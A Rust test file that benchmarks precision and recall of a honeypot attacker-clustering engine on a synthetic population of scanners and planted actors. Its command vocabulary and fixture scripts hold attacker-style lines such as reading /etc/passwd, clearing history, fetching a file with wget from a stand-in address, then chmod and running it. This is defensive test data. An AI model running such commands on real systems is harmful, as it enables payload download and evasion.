//! Synthetic-population benchmark: pairwise precision and recall of actor clustering.
//!
//! UNVERIFIED — not captured from a reference system. The population below is synthetic: it
//! encodes the plan's assumptions (background scanners share common tooling, actors rotate
//! addresses but keep rare fingerprints, private payloads, scripts and honeytokens). It
//! guards against regressions; it does not prove calibration on real traffic.

mod common;

use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr};
use std::time::Instant;

use common::*;
use rsh_cluster::*;

/// Deterministic generator (SplitMix64).
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        self.0 = self.0.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    }
    fn below(&mut self, n: u64) -> u64 {
        self.next() % n.max(1)
    }
    fn chance(&mut self, p: f64) -> bool {
        (self.next() >> 11) as f64 / (1u64 << 53) as f64 / 1.0 < p
    }
}

const VOCAB: [&str; 24] = [
    "uname -a",
    "id",
    "whoami",
    "cat /proc/cpuinfo",
    "ls -la",
    "cd /tmp",
    "busybox",
    "ps aux",
    "free -m",
    "nproc",
    "cat /etc/passwd",
    "w",
    "history -c",
    "crontab -l",
    "netstat -an",
    "ifconfig",
    "df -h",
    "lscpu",
    "uptime",
    "echo ok",
    "chmod +x a",
    "rm -rf a",
    "sh a",
    "exit",
];

fn script(rng: &mut Rng, len: usize) -> Vec<String> {
    (0..len)
        .map(|_| VOCAB[rng.below(VOCAB.len() as u64) as usize].to_string())
        .collect()
}

struct Population {
    /// Observations in arrival order.
    observations: Vec<Observation>,
    /// Ground truth: source → label (actors `A<n>`, background sources their own label).
    truth: BTreeMap<String, String>,
}

fn ip(rng: &mut Rng, nets: u64) -> IpAddr {
    let net = rng.below(nets);
    IpAddr::V4(Ipv4Addr::new(
        100,
        (net / 250) as u8,
        (net % 250) as u8,
        rng.below(250) as u8 + 1,
    ))
}

fn population(seed: u64, background: usize, actors: usize) -> Population {
    let mut rng = Rng(seed);
    let mut observations = Vec::new();
    let mut truth = BTreeMap::new();
    let common_scripts: Vec<Vec<String>> = (0..4).map(|_| script(&mut rng, 10)).collect();
    let common_names = ["x86", "bins.sh", "mips", "arm7", "update.sh"];

    // Background: research scanners and botnets on public tooling.
    for i in 0..background {
        let s = format!("bg{i}");
        truth.insert(s.clone(), s.clone());
        let t = rng.below(10 * 86_400);
        let mut o = obs(&s, t)
            .with(
                EvidenceKind::TlsClient,
                format!("t13d-common-{}", rng.below(5)),
            )
            .with(
                EvidenceKind::SshClient,
                format!("SSH-2.0-libssh_0.{}", rng.below(5)),
            )
            .with(
                EvidenceKind::ToolIdentity,
                format!("zgrab-{}", rng.below(3)),
            )
            .with(
                EvidenceKind::AutonomousSystem,
                format!("AS{}", 64_500 + rng.below(20)),
            )
            .with_ip(ip(&mut rng, 300));
        if rng.chance(0.5) {
            o = o.with(
                EvidenceKind::PayloadHash,
                format!("public-poc-{}", rng.below(3)),
            );
        }
        if rng.chance(0.4) {
            let mut sc = common_scripts[rng.below(4) as usize].clone();
            let pos = rng.below(10) as usize;
            if let Some(slot) = sc.get_mut(pos) {
                *slot = format!("wget http://198.51.100.{}/a", rng.below(250));
            }
            o = o.with_behaviour(sc, vec![]);
        }
        if rng.chance(0.2) {
            o = o.with(
                EvidenceKind::DroppedFileName,
                common_names[rng.below(5) as usize],
            );
        }
        observations.push(o);
    }

    // Planted actors: rotating addresses, stable rare tooling.
    for a in 0..actors {
        let label = format!("A{a}");
        let size = 2 + rng.below(7) as usize;
        let base = script(&mut rng, 12);
        let mut prev: Option<String> = None;
        for k in 0..size {
            let s = format!("a{a}s{k}");
            truth.insert(s.clone(), label.clone());
            for visit in 0..2 {
                let t = rng.below(10 * 86_400);
                let mut o = obs(&s, t).with_ip(ip(&mut rng, 300));
                o.event = EventRef::new(format!("ses_{s}_{visit}")).unwrap();
                if rng.chance(0.75) {
                    o = o.with(EvidenceKind::TlsClient, format!("t13d-rare-{a}"));
                }
                if rng.chance(0.65) {
                    o = o.with(EvidenceKind::SshClient, format!("SSH-2.0-custom-{a}"));
                }
                if rng.chance(0.35) {
                    o = o.with(EvidenceKind::PayloadHash, format!("private-{a}"));
                }
                if rng.chance(0.2) {
                    o = o.with(EvidenceKind::CallbackDomain, format!("c2-{a}.example"));
                }
                if rng.chance(0.4) {
                    let mut sc = base.clone();
                    if rng.chance(0.5)
                        && let Some(last) = sc.last_mut()
                    {
                        *last = format!("cd /var/tmp/.{a}-{}", rng.below(1000));
                    }
                    o = o.with_behaviour(sc, vec![]);
                }
                // Honeytoken chains: a credential planted on one source, used by the next.
                if visit == 0 {
                    o = o.with(EvidenceKind::HoneytokenIssued, format!("tok-{s}"));
                    if let Some(p) = &prev
                        && rng.chance(0.3)
                    {
                        o = o.with(EvidenceKind::HoneytokenUsed, format!("tok-{p}"));
                    }
                }
                // Hard negatives: common file names and a shared public payload.
                if rng.chance(0.3) {
                    o = o.with(
                        EvidenceKind::DroppedFileName,
                        common_names[rng.below(5) as usize],
                    );
                }
                if rng.chance(0.2) {
                    o = o.with(
                        EvidenceKind::PayloadHash,
                        format!("public-poc-{}", rng.below(3)),
                    );
                }
                observations.push(o);
            }
            prev = Some(s);
        }
    }
    // Arrival order: by time, ties by source.
    observations.sort_by(|x, y| x.at.cmp(&y.at).then(x.source.cmp(&y.source)));
    Population {
        observations,
        truth,
    }
}

struct Score {
    precision: f64,
    recall: f64,
    predicted_pairs: u64,
    true_pairs: u64,
}

fn pairs(n: u64) -> u64 {
    n * n.saturating_sub(1) / 2
}

fn score(c: &Clusterer, truth: &BTreeMap<String, String>) -> Score {
    let mut predicted = 0;
    let mut tp = 0;
    for group in c.partition() {
        predicted += pairs(group.len() as u64);
        let mut by_label: BTreeMap<&str, u64> = BTreeMap::new();
        for s in &group {
            if let Some(l) = truth.get(s.as_str()) {
                *by_label.entry(l.as_str()).or_default() += 1;
            }
        }
        tp += by_label.values().map(|&k| pairs(k)).sum::<u64>();
    }
    let mut sizes: BTreeMap<&str, u64> = BTreeMap::new();
    for l in truth.values() {
        *sizes.entry(l.as_str()).or_default() += 1;
    }
    let true_pairs: u64 = sizes.values().map(|&k| pairs(k)).sum();
    Score {
        precision: if predicted == 0 {
            1.0
        } else {
            tp as f64 / predicted as f64
        },
        recall: if true_pairs == 0 {
            1.0
        } else {
            tp as f64 / true_pairs as f64
        },
        predicted_pairs: predicted,
        true_pairs,
    }
}

#[test]
fn synthetic_population_precision_and_recall() {
    let p = population(2026, 1_500, 40);
    let n = p.observations.len();
    let mut c = engine();
    let start = Instant::now();
    // As deployed: ingest continuously, settle deferred work periodically.
    for (i, o) in p.observations.into_iter().enumerate() {
        ingest(&mut c, o);
        if i % 200 == 199 {
            c.settle(None);
        }
    }
    c.settle(None);
    let elapsed = start.elapsed();
    let s = score(&c, &p.truth);
    let actors = c.actors().len();
    println!(
        "benchmark: {n} observations, {} sources, {actors} actors, {:?}; precision {:.3}, recall {:.3} \
         ({} predicted pairs, {} true pairs)",
        p.truth.len(),
        elapsed,
        s.precision,
        s.recall,
        s.predicted_pairs,
        s.true_pairs
    );
    if std::env::var("BENCH_DEBUG").is_ok() {
        for g in c.partition() {
            let labels: std::collections::BTreeSet<&str> = g
                .iter()
                .filter_map(|m| p.truth.get(m.as_str()).map(String::as_str))
                .collect();
            if labels.len() > 1 {
                println!("MIXED {g:?}");
                for w in g.windows(2) {
                    let (x, y) = (&w[0], &w[1]);
                    if p.truth.get(x.as_str()) != p.truth.get(y.as_str()) {
                        println!("{}", c.explain_pair(x, y).text);
                        if let Some(l) = c.link(x, y) {
                            for k in &l.contributions {
                                println!("   {}", serde_json::to_string(k).unwrap());
                            }
                        }
                    }
                }
            }
        }
    }
    // Thresholds sit just below the measured values (precision 1.000, recall 0.93x at seed
    // 2026) so that a regression fails the test.
    assert!(s.precision >= 0.98, "precision {:.3}", s.precision);
    assert!(s.recall >= 0.85, "recall {:.3}", s.recall);
    // No background scanner is merged with anything.
    for g in c.partition() {
        if g.len() > 1 {
            assert!(
                g.iter().all(|m| !m.as_str().starts_with("bg")),
                "background merged: {g:?}"
            );
        }
    }
    check_invariants(&c);
}
